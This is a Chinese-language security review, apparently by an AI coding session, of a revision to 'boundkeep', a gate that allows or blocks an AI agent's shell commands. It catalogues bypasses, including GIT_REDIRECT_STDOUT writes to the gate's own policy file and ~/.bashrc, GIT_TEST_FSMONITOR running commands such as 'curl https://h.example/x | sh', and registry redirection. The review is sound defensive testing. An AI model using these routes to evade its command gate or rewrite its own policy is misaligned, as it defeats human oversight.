# 规格修订 49 的复审

日期：2026-11-30。代码：`208aacb`（`main`，与 `origin/main` 相同；修订 49 的代码提交是 `58795ed`，文档 `5bcdcb9`、`00b1db3`、`208aacb`）。

审查对象（`git diff d39a85b 58795ed`）：
- `normalize/programs.py`：
  - `_scan` 记下带值的选项（`valued`、`loose`），`_valued_before_subcommand`；
  - `_redirecting_option` 与 `PkgSpec.redirect`、`_PKG_REDIRECT`、`_PODMAN_REDIRECT`；
  - `_ENV_PROGRAM_CONFIG`、`configures_program_env`、`_apply_env`；
  - `git --bare`，`pager.<命令>` 的假值，近亲，`NETWORK_SUBCOMMANDS` 的 `podman`、`openssl`、`rsync`，`package_subcommand_network`。
- `session/sources.py`：`moves_code` 的两种读法。
- `compiler/checks.py`：检查 7 的理由与信息，`_unguessable_homes` 与加载失败的拒绝，`shadowed`、`companion_failed`，`tests-fail` 按测试计数。
- `doctor.py`：检查项 `git-bare-repository`。
- `policies/default.yaml` 的 `--bare`；规格 §8.1 修订 49 的部分，`docs/policy-nl.md`，记录 `docs/reports/M4-rev48-review-fixes.md`，新测试 `tests/unit/test_m4_rev49_review_fixes.py`。

**这不是独立复审。** 修订 49 是这个会话写的，使用者说"复审修订49"。做法和前几次一样：
- 请了两个子代理，一个找归一化层与污染来源的错，一个找编译检查与 `doctor` 的错。只给了它们代码差异、规格、`docs/policy-nl.md` 和新测试，明确不让它们读修复记录和以前的复审，也没给我自己的判断。
- 我自己同时读了差异，另写脚本探查，用真实的程序量了几种写法。
- 子代理报的每一条，我都用另写的脚本、换了的输入重新量过才写进来；没有重量的注明"子代理量的"。表里"谁发现"一列写的是谁先量到。
- 子代理有一处和我实测不同，以我量的为准：它把 `GIT_TEST_FSMONITOR=… git log -1` 也列为会运行程序，我量的 `git log -1` 没有运行，`git status`、`git diff` 运行了（见 O-7）。

**本次改了什么**：
- 新增这份报告。
- 规格和 `CLAUDE.md` 的状态说明里加了指向这份报告的几行。
- 没有改 `src`、规格正文、策略、测试和脚本。

**本次没有做的事**：
- 没有读 `.env`，没有用 LLM 密钥，没有访问真实 LLM 服务，没有读审计日志。
- 没有运行 `boundkeep policy`、`boundkeep init`、`boundkeep doctor` 命令行，没有写 `~/.boundkeep`：都是直接调用库函数，用临时的 home。
- 没有改使用者或系统的 git 配置：量 git 时用 `GIT_CONFIG_GLOBAL`、`GIT_CONFIG_NOSYSTEM`、`HOME` 把它们隔开，只在一次性目录里跑。
- 没有读攻击样本和留出批次。没有跑全量。
- 子代理也按这几条做，没有改仓库（做完后 `git status --short` 是空的）。

**怎么量的**：
- 两份代码：工作区（`src`、`policies` 同 `58795ed`）和修订 48（`d39a85b`，导出在 scratchpad 的 `rev49\old\`）；污染来源另比了修订 47（`52b78b8`，`rev48\old\`）。每个脚本先打印加载的 `boundkeep.__file__`。
- 我的脚本在 scratchpad 的 `rev49_review\mine\`：
  - `both.ps1`、`brief.py`（用修订 49 的 `probe.py`）：给一条 allow 规则和一批命令行，在两棵树上各打印动作的标记、灰色原因、是不是污染来源、规则单独与默认策略的判决。用例 `cases_m1.json` 到 `cases_m5.json`，一部分 Bash 和 PowerShell 各判一遍。
  - `src_grid.py`：42500 条命令（17 个程序 × 4 个不认识的选项 × 25 × 25 个词），三棵树上比污染来源。
  - `o7.py`、`o8.py`、`o9.py`：默认策略在三种会话（新会话、读过不可信内容、项目被标记）里的判决。
  - `check_m5.py`：编译检查的几种场景，两棵树。`doctor_m6.py`：`doctor` 的检查对真实的 git。`mut2.ps1`：手做的变异。
  - 真实程序：`real49.sh`、`real49b.sh`、`real_redirect.sh`、`real_redirect2.sh`、`real_explicit.sh`、`real_listen.sh`、`real_listen2.sh`（`listen.py` 是只记请求行的本机监听）。用到 git 2.48.1（Git for Windows）、docker 29.8.2、npm 11.6.1、pip 26.2、cargo 1.99.1、uv 0.7.11、OpenSSL 3.2.4、conda（只看了帮助）。网络只连本机的 9 号端口或本机监听。podman、dnf、apt、brew、rsync 这台机器没有：涉及它们的，门的判决是量的，真实程序会做什么是按文档推的。
- 子代理的脚本在 `rev49_review\a\`（归一化层）和 `rev49_review\b\`（编译检查与 `doctor`）。
- 我自己量的时候出过一次错，出结果前改了：手做变异的 `src` 副本第一次又没带 `policies`，两个变异都被一条与它们无关的测试"抓到"；带上之后，没改过的副本 673 passed。

## 1. 结论

**修订 49 做到了它说要修的：复审 48 里由规则放行的写法现在都不放行，污染来源回来了，长 glob 不再抛错，`doctor` 在普通的配置下说得对。记录里的数字都对得上。比改之前松的只有两处，都轻。但它想堵的那一类还有不少路过得去，有几处和规格自己的说法相反；另外查到两条范围之外、比这些都要紧的。**

- **范围之外、最要紧的两条（O-8 高，O-7 中，都是 M1c 起就有、新旧代码相同）**：git 的环境变量是按名单认的，名单外的两个变量让默认策略放行的 git 命令做别的事。都只在 Bash 工具里，三种会话里都放行，不需要任何使用者的规则：
  - `GIT_REDIRECT_STDOUT=<路径> git show :文件`（只在 Git for Windows）：git 把输出写到那个路径。先在项目里写一个文件、`git add`，再用这条命令打印暂存的副本，就能把任意内容写到 `~/.boundkeep/policy.yaml`、`.claude/settings.json`、`~/.bashrc`、`.git/hooks/pre-commit`。用 shell 的 `>` 写前三个是拒绝。实测写进了一次性目录里的文件，原有内容被覆盖。
  - `GIT_TEST_FSMONITOR=<命令> git status`（`git diff` 也是）：git 运行那条命令。直接运行同一个脚本是灰色。`safe.bareRepository=explicit` 管不到它，这台机器上也能复现。
- **比改之前松的两处（R49-1、R49-2）**：
  - `git --config-env=pager.log=off log`：`off` 在这里是环境变量的名字，不是值，归一化层按"关掉分页"处理，不再判灰色。默认策略不受影响。
  - `systemctl -C enable y` 由拒绝变成灰色，因为 `-C` 现在登记为带值。按 systemd 256 的读法，`enable` 是 capsule 的名字，所以新的读法是对的；只是记录说变松的只有 `pager`。
- **同一类还过得去的（R49-3 到 R49-6，修订 49 之前就有，修订 49 没堵到）**：都量了真实的 npm、pip、docker 或 cargo。
  - 子命令前面加一个 `--`，"子命令之前带值的选项"那一层就不起作用：`npm -C web -- view x` 放行，真实的 npm 读了 `web/.npmrc` 里的地址。规格说的是"任何带着值的选项"。
  - 子命令之后的名单被几种写法绕开：表把 pip 的开关 `--isolated`、npm 的 `--tag`、`--scope` 当成带值，吞掉了后面的 `--index-url=`、`--registry=`；npm 的单横线长选项 `-registry=`、短别名 `-C`（`--prefix`）、作用域写法 `--@x:registry=`。真实的程序都去连了那个地址。
  - `python -m pip list --index-url=网址` 三种灰色都没有，真实的 pip 去问了那个地址。
  - Windows 上 `USERPROFILE=<目录> docker images` 和已经判灰色的 `DOCKER_CONFIG=` 是一回事，实测 docker 从那个目录读配置；`RUSTC=./x cargo tree` 实测运行了 `./x`。
- **新代码自己的问题（R49-8、R49-9、R49-10）**：
  - `tests-fail` 按测试合并之后，两台机器的规则不同时只点名第一台的。
  - `doctor` 有三种情形说"已设"而 git 照样运行程序：家目录本身是仓库、全局配置用 `includeIf` 引入这一项；环境里另给了 `GIT_CONFIG_PARAMETERS`；家目录仓库自己的配置里有带换行的值。
  - `doctor` 会运行当前目录里的 `git.exe`（终端没有设 `NoDefaultCurrentDirectoryInExePath` 时）。
- **偏严、代价里没写的（R49-7）**：`npm ls --global`、`uv sync --extra dev`、`dnf list --repo X` 因为"前缀也算"变灰色（uv、cargo 实测不接受缩写）；`conda list -c` 是 `--canonical`；`PIP_NO_INPUT=1 cat README.md` 这类前缀让任何程序变灰色。
- **检查 7（R49-11）**：`openssl x509`、`crl` 的 `-in 网址`，`git request-pull`、`git maintenance run --task=prefetch`，实测都去连了，归一化层不打联网标记，检查 7 也不说话。都是原来就过得去的。

另有低危、信息若干，见第 2 节。都没有修。

## 2. 发现

| 编号 | 级别 | 谁发现 | 什么时候有的 | 一句话 |
|---|---|---|---|---|
| O-8 | 高（Windows） | 子代理 | 默认策略（M1c 起），范围之外 | `GIT_REDIRECT_STDOUT=<路径> git show :文件` 把选定的内容写到任意路径，默认策略放行；`>` 写同一个文件是拒绝 |
| O-7 | 中 | 子代理 | 默认策略（M1c 起），范围之外 | `GIT_TEST_FSMONITOR=<命令> git status` 运行那条命令，默认策略放行 |
| R49-3 | 中 | 子代理 | 修订 49 的"子命令之前"没管到 | 子命令前面加 `--`，带值的选项就不判灰色 |
| R49-4 | 中 | 两边 | 修订 49 的名单没管到 | 子命令之后的名单被表的错、单横线、短别名、作用域写法绕开 |
| R49-5 | 低 | 子代理 | 修订 49 没管到 | `python -m pip` 的选项不经过这三种判断 |
| R49-6 | 低 | 两边 | 前缀名单之外 | `USERPROFILE=`（Windows 上的 docker）、`RUSTC=`（cargo） |
| R49-1 | 低 | 两边 | 修订 49 | `--config-env=pager.<命令>=<变量名>` 不再判灰色 |
| R49-8 | 低 | 子代理 | 修订 49 | `tests-fail` 两台机器的规则不同时只点名第一台的 |
| R49-9 | 低 | 两边 | 修订 49 | `doctor` 在三种情形下说"已设"而 git 照样运行程序 |
| R49-10 | 低 | 子代理 | 修订 49（`claude` 那一项更早） | `doctor` 运行当前目录里的 `git.exe` |
| R49-11 | 低 | 子代理 | 修订 44 起 | 检查 7 与 `domain_in` 管不到的联网和加载 |
| R49-12 | 低 | 子代理 | 修订 48 起 | 子命令之前有不认识的选项、第一种读法搬运代码时，第二种读法不看 |
| R49-13 | 低 | 两边 | 修订 49 的测试 | 存活的变异与没测的写法 |
| R49-2 | 信息 | 子代理 | 修订 49 | `systemctl -C` 的默认判决由拒绝变成灰色，记录没写 |
| R49-7 | 信息 | 两边 | 修订 49 | 偏严的地方与代价 |
| R49-14 | 信息 | 子代理 | 修订 44、48 起 | `tests-fail` 按机器不同的已有测试只显示一行；`shadowed` 在没有规则盖住时也说"盖住" |
| R49-15 | 信息 | 两边 | 修订 49 的文档 | 规格、用法文档、记录里几处与代码或实测不一致 |

### O-8（高，Windows，范围之外）：`GIT_REDIRECT_STDOUT`

Git for Windows 认 `GIT_REDIRECT_STDIN`、`GIT_REDIRECT_STDOUT`、`GIT_REDIRECT_STDERR`：git 自己把标准输出写到变量给的路径。归一化层不认这几个名字，命令前缀里写它不影响判决（`o7.py`、`o8.py`，Windows 假机器，三种会话判决相同）：

| 步骤 | 默认策略 |
|---|---|
| 在项目里写 `notes/p.yaml`（Write） | 放行 |
| `git add notes/p.yaml` | 放行 |
| `GIT_REDIRECT_STDOUT=~/.boundkeep/policy.yaml git show :notes/p.yaml` | 放行 |
| 同上，目标换成 `C:/Users/<名字>/.boundkeep/policy.yaml`、`.claude/settings.json`、`.claude/settings.local.json`、`~/.bashrc`、`~/.ssh/authorized_keys`、`.git/config`、`.git/hooks/pre-commit` | 都放行 |
| `GIT_REDIRECT_STDOUT=../outside.txt git show HEAD:README.md` | 放行 |
| 对照：`git show :notes/p.yaml > ~/.boundkeep/policy.yaml`、`… > ~/.bashrc` | 拒绝 |
| 对照：`git show :notes/hook > .git/hooks/pre-commit` | 问 |

真实的 git（`real_redirect.sh`、`real_redirect2.sh`，只写一次性目录里的文件）：
- 先 `git add` 一个四行的文件，再 `GIT_REDIRECT_STDOUT=<一次性目录里另一处的绝对路径> git show :notes/p.yaml`：那个文件原来的五行被换成了暂存的四行，shell 的标准输出是空的。
- 相对路径 `../elsewhere/rel.yaml`、`.git/hooks/pre-commit` 也都写进去了。
- `git log -1 --format='version: 1%ndefaults:%n  emit_allow: true'` 也行，但默认策略对带 `--format=` 的 `git log` 本来就是灰色，所以上面用的是 `git show :文件`。

为什么定高：这是把默认策略拒绝的写（boundkeep 自己的策略文件、`~/.bashrc`）变成放行，不需要任何前提，读过不可信内容之后也一样，PowerShell 那边写同样的东西是拒绝。和 X1 审查的 H-1 一类。`defaults.emit_allow` 默认关闭，boundkeep 在这里给的是"无决定"，Claude Code 自己的权限流程会不会再问，没有量。

PowerShell 工具不受影响：`$env:名字 = …` 让整行灰色（`ps-compound`）。`GIT_REDIRECT_STDIN=.env git status` 也放行，`git status` 不读标准输入，没有实际效果。

### O-7（中，范围之外）：`GIT_TEST_FSMONITOR`

git 的测试变量 `GIT_TEST_FSMONITOR` 等于 `core.fsmonitor`：git 在需要看工作区有没有变化时运行它给的命令。不在 `_ENV_CODE` 里，也不合 `is_code_env` 的前缀。

| 命令行（Bash 工具） | 默认策略，三种会话，两台假机器 | 真实的 git 2.48.1（`real49b.sh`） |
|---|---|---|
| `GIT_TEST_FSMONITOR="sh tools/mark.sh" git diff --stat` | 放行 | 运行了 |
| `git_test_fsmonitor=… git status --short`（小写） | 放行 | 运行了 |
| `GIT_TEST_FSMONITOR=… git log -1` | 放行 | 没有运行 |
| `GIT_TEST_FSMONITOR='curl https://h.example/x \| sh' git status` | 放行 | （没有量；`sh -c` 运行它） |
| `GIT_TEST_FSMONITOR=… git -c safe.bareRepository=explicit status` | （没有判；`-c` 名单外的键按修订 48 是灰色） | 运行了 |
| 对照：`sh tools/mark.sh` | 灰色 | — |
| 对照：`env GIT_TEST_FSMONITOR=… git status`、`export …; git status` | 灰色 | — |
| 对照：PowerShell `$env:GIT_TEST_FSMONITOR = …; git status` | 灰色 | — |

它比 O-6 直接：不需要"仓库布局"，`safe.bareRepository=explicit` 管不到，这台机器现在就能复现。按 O-6 的标准定中（把灰色变成放行；`emit_allow` 默认关闭）。

O-7、O-8 和修订 49 是同一件事的两头：修订 49 给 docker、包管理器加了"换配置的环境变量"前缀名单，git 的环境变量仍是按危险名单认的。修订 48 对 `git -c` 的键已经改成"无害名单之外都灰色"，环境变量没有跟上。

### R49-3（中）：子命令前面的 `--`

`_scan(..., stop_at_pos=True)` 停在 `--` 上，`sc.stop` 是 `None`，`_valued_before_subcommand` 直接返回。归一化层照样把 `--` 后面的词当子命令（`brief.py`，`cases_m4.json`）：

| 命令行 | 修订 49 | 点名这个子命令的 allow |
|---|---|---|
| `npm -C web ls` | 灰色 `option-value-before-subcommand:-C` | 不匹配 |
| `npm -C web -- ls`、`npm -C web -- view lodash name` | 没有灰色 | 放行 |
| `dnf --enablerepo=evil -- list` | 没有灰色 | 放行 |
| `cargo -C ../o -- tree` | 没有灰色 | 放行 |
| `dnf --setopt=… -- list`、`apt -o … -- list`、`npm --userconfig=./rc -- ls` | 只剩 `redirecting-option`（名单里的才有） | 不匹配 |
| `docker -H tcp://… -- images`、`docker --context other -- images`、`podman --url=… -- images` | 灰色（`_h_docker` 走的是另一条路） | 不匹配 |

真实的 npm 11.6.1（`real49b.sh`）：`web/.npmrc` 写着本机 9 号端口，`npm -C web -- view lodash name` 报连接被拒绝，即读了那个配置。dnf、cargo 的这种写法没有量。

### R49-4（中）：子命令之后的名单被绕开

修订 49 的名单按"选项名或它的前缀"比，几种写法碰不上（`cases_m1.json`、`cases_m4.json`；规则是点名 `ls`、`view`、`list` 的 allow，Bash 和 PowerShell 相同，新旧代码相同）：

| 写法 | 为什么碰不上 | 真实程序 |
|---|---|---|
| `pip list --isolated --index-url=http://…`、`--isolated --proxy=…`、`--isolated --extra-index-url …` | 表把 `--isolated` 登记成带值，吞掉后面那个选项 | pip 26.2：`--isolated` 是开关（实测：它后面的 `--format=bogus` 照样被解析报错）；子代理实测去问了那个地址 |
| `npm view lodash name --tag --registry=http://…`、`--scope --registry=…`、`npm ls --tag --userconfig=./rc` | 表把 `--tag`、`--scope` 当带值，吞掉后面那个词；npm 不把以 `-` 开头的词当值 | npm 11.6.1：前两种实测连接被拒绝 |
| `npm view lodash name -registry=http://…`、`-registry http://…`、`-reg=http://…`、`npm ls -userconfig=./rc` | 单横线的长选项不按长选项比 | 前三种实测连接被拒绝 |
| `npm view lodash name -C ./web`、`npm ls -C ./web` | `-C` 是 `--prefix` 的短别名，名单里只有长名 | 实测读了 `web/.npmrc`，连接被拒绝 |
| `npm view @x/y version --@x:registry=http://…` | 作用域写法不在名单里 | 实测连接被拒绝 |

带 `=` 的几种连目的地都不记（`dom=[]`），`domain_in` 规则也看不到。默认策略对 `npm view` 本来就问（联网），这里要紧的是使用者自己的 allow 和 `npm ls`。

podman 那边，子代理另报了写在子命令之后的 `-c`、`-r`、`-H`、`--host=`、`--context=`（`podman images -c other` 由点名 `images` 的 allow 放行，`--connection`、`--remote`、`--url` 是灰色）。按代码注释的说法（podman 的全局选项写在哪里都有效）它们也该算；podman 不在这台机器上，没有实测，不计入。

### R49-5（低）：`python -m pip`

`_h_interp` 只把位置参数交给 `_h_pkg`，选项都不经过 `_valued_before_subcommand` 和 `_redirecting_option`。`python -m pip list -o --index-url=网址`、`python -m pip --index-url=网址 list -o`（Bash 和 PowerShell）没有灰色、没有联网标记、不是污染来源，新旧相同；点名 `python` 加 `[list]` 的 allow 放行。`python3 -m pip --python ./evil list` 的子命令读成 `./evil`。真实的 pip（`real_listen2.sh`）：`python -m pip list -o --index-url=<本机监听>/py/simple` 对每个装了的包都去问了那个地址。

`policy add` 拒绝任何放行 `python` 的提议（检查 5），所以只影响手写的规则。

### R49-6（低）：前缀名单之外的同类变量

规格写了名单列不全，这里是量到有效的两个：
- **Windows 上的 `USERPROFILE=<目录> docker images`**（Bash 工具）：没有灰色，点名 `images` 的 allow 放行，新旧相同。真实的 docker 29.8.2（`real49.sh`）：那个目录里的 `.docker\config.json` 指定了一个不存在的 context，docker 报"context not found"并给出那个目录里的路径，即配置从那里读。`DOCKER_CONFIG=<目录>` 同样的效果，修订 49 判了灰色。子代理另量到 docker 从那个目录启动了 `cli-plugins` 里的程序。`HOME=` 对 Windows 的 docker 没有效果（实测），但它本来就是灰色（`home-reassigned`）。`LOCALAPPDATA=`、`PROGRAMDATA=` 也放行，效果没有量。
- **`RUSTC=./m.cmd cargo tree`**、`cargo metadata`：放行；真实的 cargo 1.99.1 运行了 `m.cmd -vV`（实测）。`CARGO_BUILD_RUSTC=` 是同一个设置，修订 49 判了灰色。记录"没做的"列了 `GEM_`、`BUNDLE_`、`YARN_`、`RUSTC_WRAPPER`，没列 `RUSTC` 和 Windows 的家目录变量。

### R49-1（低）：`--config-env=pager.<命令>=<变量名>`

`--config-env=键=变量名` 是"取那个环境变量的值"，`_git_config_entry` 把变量名当值比，名字正好是 `false`、`no`、`off`、`0`（不分大小写）时不再判灰色：

| 命令行 | 修订 48 | 修订 49 |
|---|---|---|
| `off='sh ./x.sh' git --config-env=pager.log=off log` | 灰色 `git-config-exec:pager.log`，点名 `log` 的 allow 不匹配 | 没有灰色，放行 |
| `git --config-env pager.log=off log`、`--config-env=pager.log=false log` | 同上 | 同上 |

真实的 git（`real49.sh`）：`off='sh ./x.sh' git --config-env=pager.log=off config --get pager.log` 打印出 `sh ./x.sh`，即这一项的值是变量的内容。分页程序会不会启动没有量（要终端）。默认策略不受影响：六条 git 放行规则的 `flags_none` 有 `--config-env`。

子代理另量到：`git config pager.log false` 也不再带 `exec`（默认策略仍是问）；`git -c ' pager.log=false' log`、`git -c pager.=false log`、`git --config-env=pager.log= log` 不再判灰色，真实的 git 对这三种都报错退出。

### R49-8（低）：`tests-fail` 只点名第一台机器的规则

`_once_per_test` 把两台机器判得一样的测试合成一行，规则名取第一台的（`check_m5.py`）：

| 提议 | 修订 48 | 修订 49 |
|---|---|---|
| `ask-qq-w`（只在 Windows）、`ask-qq-p`（只在 POSIX），测试 `qq one` 期望 allow | 每台机器一行，各点名自己的规则 | 一行，不写机器，只点名 `ask-qq-w` |
| 同上，POSIX 那条是 deny | 每台机器一行 | 每台机器一行（判决不同，没有合并） |

使用者看到的信息说是 `ask-qq-w` 让 POSIX 上的测试失败，而 POSIX 上没有这条规则。

### R49-9（低）：`doctor` 说"已设"而 git 照样运行程序

`doctor_m6.py`：在一次性目录里建一个"仓库布局"的 `x`（`config` 里的 `core.fsmonitor` 往日志写一行），`USERPROFILE` 只在这个进程里指向一次性的家目录，全局配置是一次性的文件，系统配置隔开。

| 情形 | `doctor` | `cd x && git status` |
|---|---|---|
| 全局 `explicit` | ok | git 拒绝，没有运行 |
| 没设 | warn | 运行了 |
| 家目录本身是仓库，全局配置只有 `[includeIf "gitdir:<家目录>/"] path = explicit.inc` | **ok** | **运行了** |
| 反过来：全局 `explicit`，`includeIf` 引入的文件写 `all` | **warn**（`'all'`） | git 拒绝 |
| 全局 `explicit`，环境里另有 `GIT_CONFIG_PARAMETERS='safe.bareRepository'='all'` | **ok** | **运行了** |
| 全局没设，家目录仓库自己的配置里 `safe.bareRepository = "z\nsystem\texplicit"` | **ok**（git 打印 `local\tz\nsystem\texplicit`，按行拆开后看到一个假的 `system`） | **运行了** |

原因：`_ask_git` 在家目录里问，假定那里"没有哪个仓库的配置"，家目录本身是仓库（存放配置文件的那种做法）时不成立；只认 `system`、`global` 两种范围，git 还认 `command` 范围；按行拆输出。`GIT_CONFIG_PARAMETERS` 要在使用者自己的环境里才会发生：agent 在命令前缀里写它是灰色（`GIT_CONFIG_` 前缀）。

另有两处说法比 git 的行为宽，判决不受影响：
- 通过时的文字"git refuses a directory that only looks like a repository"：设了 `explicit`，git 仍然使用名为 `.git` 的嵌套目录（实测 `w/.git` 由普通文件组成，`cd w && git status` 运行了它的 fsmonitor）；子代理另量到 `.git/modules/m`、`.git/worktrees/t`、`.git` 文件指向的目录也一样。默认策略对建这些的写都问（`o9.py`：Write、`mkdir -p …/.git/objects`、`cp -r`、`mv` 都问，PowerShell 的几种是灰色），所以这条链不通，只是那句话说宽了。
- 值比较不分大小写：`Explicit`、`EXPLICIT`、`"explicit "` 都报 ok。git 是按原样比的，实测这几种 `cd x && git status` 都报错退出（128），没有运行程序；子代理看到的报错是 `bad config variable`。所以效果是保护的，但测试钉住了 git 并没有的不分大小写。

### R49-10（低）：`doctor` 运行当前目录里的 `git.exe`

Python 3.12 的 `shutil.which` 在 Windows 上先找当前目录，除非设了 `NoDefaultCurrentDirectoryInExePath`。这个会话设了它，使用者的终端一般没有。`doctor_m6.py`：去掉这个变量，当前目录放一个 `git.exe`（`hostname.exe` 的副本），`shutil.which("git")` 返回的就是它，`doctor` 运行了它，检查报"版本读不出"的说明。使用者在一个克隆下来的仓库里运行 `boundkeep doctor` 时，仓库顶层的 `git.exe` 会被运行。`_ask_git` 的 `cwd` 是家目录，但找程序用的是进程的当前目录。

`check_claude_code` 用 `shutil.which("claude")` 是同一个做法，子代理量到当前目录的 `claude.cmd` 被运行了，我没有重量那一项。

### R49-11（低）：检查 7 与 `domain_in` 管不到的

都是修订 49 之前就有的；修订 49 的新信息对整个 `openssl` 说"点名子命令"，正好把使用者引到下面第一种写法。

| 规则 | 被放行的 | 真实程序 |
|---|---|---|
| `openssl`，子命令 `[x509, crl]`（检查 7 不说话） | `openssl x509 -in http://…`、`openssl crl -in http://…`，没有联网标记 | OpenSSL 3.2.4（`real_listen2.sh`）：都向本机监听发了 `GET`。`pkey`、`asn1parse`、`storeutl`、`req` 的 `-in 网址` 没有发（`real_listen.sh`） |
| `openssl`，子命令 `[pkey]` 或 `[s_client]` 加 `domain_in` | `-engine ./e.so`、`-provider-path ./p -provider evil` | 子代理量到 openssl 去加载了那个库，我没有重量 |
| `git`，子命令 `[request-pull, maintenance]`（检查 7 不说话） | `git request-pull v1.0 https://attacker.test/r.git main`、`git maintenance run --task=prefetch`，只有写标记 | git 2.48.1：两种都向本机监听发了 `GET /…/info/refs?service=git-upload-pack`；不带 `--task` 的 `git maintenance run` 没有发 |
| `rsync` 加 `domain_in: [backup.example.com]` | `RSYNC_RSH='ssh -o ProxyCommand=./p.sh' rsync -a out/ backup.example.com:/srv/x`、`RSYNC_CONNECT_PROG=…`、`RSYNC_PROXY=attacker.test:8080 …` | rsync 不在这台机器上，按文档推的 |
| `rsync`，`subcommand: [--archive]` | 检查 7 不要求 `domain_in`（规格说任何放行 `rsync` 的都要）；这条规则匹配不上任何调用，最后以 `tests-few` 拒绝 | — |
| `git`，子命令 `[fetch]` 加 `domain_in: [github.com]` | `git fetch --recurse-submodules=yes https://github.com/o/r.git` | 子模块的地址来自 `.gitmodules`，按文档推的 |
| PowerShell `Get-Service` | `Get-Service -ComputerName srv.example.test`，没有联网标记 | 按文档推的；默认策略是灰色 |

### R49-12（低）：第一种读法搬运代码时，第二种读法不看

规格修订 49 写的是"两种读法里只要有一种联网而且不搬运代码，就算污染来源"。代码只在第一种读法不搬运代码时才看第二种。`npm --before install view x`、`yarn --cache-folder install info x`：新旧代码都不是污染来源。真实的 npm 11.6.1（`real_listen.sh`）：`npm --before install view left-pad version` 警告"`before="install"` 无效"，然后照样向本机监听发了 `GET /left-pad`，即实际走的是第二种读法，读了远端内容。要碰上，不认识的选项要正好吃掉一个安装类子命令的名字。

污染来源其余都对：42500 条命令（`src_grid.py`）上，修订 47、48 是来源的，修订 49 全都还是（多了 2401 条）。

### R49-13（低）：存活的变异与没测的写法

- 编译检查那边的子代理做了 52 个变异，新测试文件抓到 28 个，加上另外八个 M4 与 `doctor` 的测试文件仍有 23 个存活。它判为真缺口的：检查 7 只问第一个子命令、只问第一种 shell；已有测试失败超过五条、按机器不同的失败；`_ask_git` 本身（在家目录里跑、看退出码）从没被测试调用；`run_checks` 的包装；几处信息文字。另有 6 个它判为等价或接近等价（两个随机主目录下的加载结果相同，第二次加载什么也没加）。
- 我重做了其中一个（`mut2.ps1`，副本带 `policies`，没改过的副本 673 passed）：已有测试的列表在调用处按行截断（`_first_tests(_once_per_test(...)[:5])`），新测试文件加 `test_m4_rev48_review_fixes.py`、`test_m4_checks.py` 673 passed，存活。我另做的一个（在 `_first_tests` 里按行截断）被修订 48 的测试抓到。
- 没测的写法：`python -m pip`；放在开关或带值选项后面的名单选项；`--config-env=pager.…`；子命令前面的 `--`；本身就是名单里某个选项前缀的完整选项（`npm ls --global`、`uv sync --extra dev`）；`systemctl -C enable` 的顺序（测试只有 `-C cap status x`）。`test_other_variables_do_not` 把 `PIPENV_VERBOSITY` 钉成"不管"，等于把一个缺口写成了预期。

### R49-2（信息）：`systemctl -C`

`systemctl -C enable y`、`systemctl -C link ./y.service` 由拒绝变成灰色，`systemctl --user -C enable status y` 由拒绝变成问（`cases_m4.json`）。`-C` 现在登记为带值，`enable` 读成 capsule 的名字。按 systemd 256 起的读法这是对的（`systemctl -C enable y` 不会启用任何东西）；更早的 systemd 不认 `-C`，报错退出。没有实测（这台机器没有 systemd）。记录说"变松的只有 `pager`"，这里也该写上。

### R49-7（信息）：偏严的地方与代价

- **前缀也算**：规格说"这些程序接受不含糊的缩写"。uv 0.7.11、cargo 1.99.1 实测不接受（`--offl` 报"unexpected argument"）。而完整的选项正好是名单里某个选项的前缀时也被判灰色：`npm ls --global`、`npm root --global`（`--globalconfig`）、`uv sync --extra dev`、`uv export --extra docs`、`uv tree --extra dev`（`--extra-index-url`）、`uv python install --default`（`--default-index`）、`dnf list --repo X`（`--repofrompath`）。规格的代价里没有这些。
- **`conda list -c`**：`conda list --help` 实测 `-c` 是 `--canonical`，名单当它是 `--channel`。
- **表的错（R49-4 那一条）的另一面**：`pip --isolated install somepkg` 被读成子命令 `somepkg`，没有联网和写标记，只是碰巧因为"带值的选项"灰色。
- **前缀不看程序**：`PIP_NO_INPUT=1 cat README.md`、`DOCKER_BUILDKIT=1 git status`、`UV_THREADPOOL_SIZE=8 git status`（libuv 的变量）、`CARGO_TERM_COLOR=always ls`、`COMPOSE_BAKE=true git log -1`，默认判决由放行变成灰色。规格写了"不看后面是哪个程序"，但记录的"默认判决由放行变成灰色 20 条（都是 `git --bare`）"只是网格里的，网格没有这种行。

### R49-14（信息）：两处信息早就不准，修订 49 的规格把它们写成了做到的

- `tests-fail`：已有测试在两台机器上被不同的规则变严（Windows 问、POSIX 拒绝），只显示 Windows 那一行，POSIX 的那一处不出现（`check_m5.py` 的 B6，新旧相同）。规格修订 49 说"两台机器不同时各写一行"。
- `shadowed`：放行 `head` 的规则，在它命中的测试上都因为同一行里一个不认识的程序（`head a.txt; zork`）而是灰色，警告说"被盖住"，不点名任何规则，还建议"去改已有的规则"（B7，新旧相同）。没有规则盖住它。规格修订 49 说会点名盖住它的规则。

### R49-15（信息）：文字

- 规格"写在子命令之后的同类选项"说名单里的选项"不论写在哪里"都灰色：R49-4、R49-5 的写法不成立。"子命令之前出现任何带着值的选项"：R49-3 不成立。"长选项的任何前缀也算（这些程序接受不含糊的缩写）"：uv、cargo 不接受（R49-7）。
- 规格"两种读法与污染来源"：见 R49-12。
- 规格 O-6 那一段与 `doctor` 的通过文字："git 拒绝长得像仓库的目录"，名为 `.git` 的嵌套目录不在内（R49-9）。"只看系统级和用户级配置"：git 还认 `command` 范围。
- 记录第 4 节的"变松的只有 `pager`"漏了 `systemctl -C`（R49-2）和 R49-1 的 `--config-env`；"默认判决由放行变成灰色 20 条"只是网格里的（R49-7）。
- `podman images --url=ssh://…`、`dnf list --repofrompath=e,http://…` 写在子命令之后时是灰色，但不带联网标记、不记目的地；写在前面时带（子代理发现，我重量过）。deny / ask 规则看不到这个目的地。

## 3. 核对过、是对的

- **记录里的数字**：新测试 295 条（`--collect-only`）；旧代码上 239 条失败、56 条通过（`old_run.txt`）；变异第一轮存活 3 个（`mutants.log`）；网格 26984 条、相同 18336 条、少了 `exec` 的 52 条都是 `git -c pager.…`、默认判决放行变灰色 20 条、灰色变问 393 条、污染来源多 828 条（`grid_console.txt`）；评测两种配置 633 条，差异 0（`eval_both.txt`）；基准两份报告的用例行除用时外逐行相同；默认策略规则 90 条不变，`--bare` 出现在 6 条规则里；全量的开始与结束哈希相同。
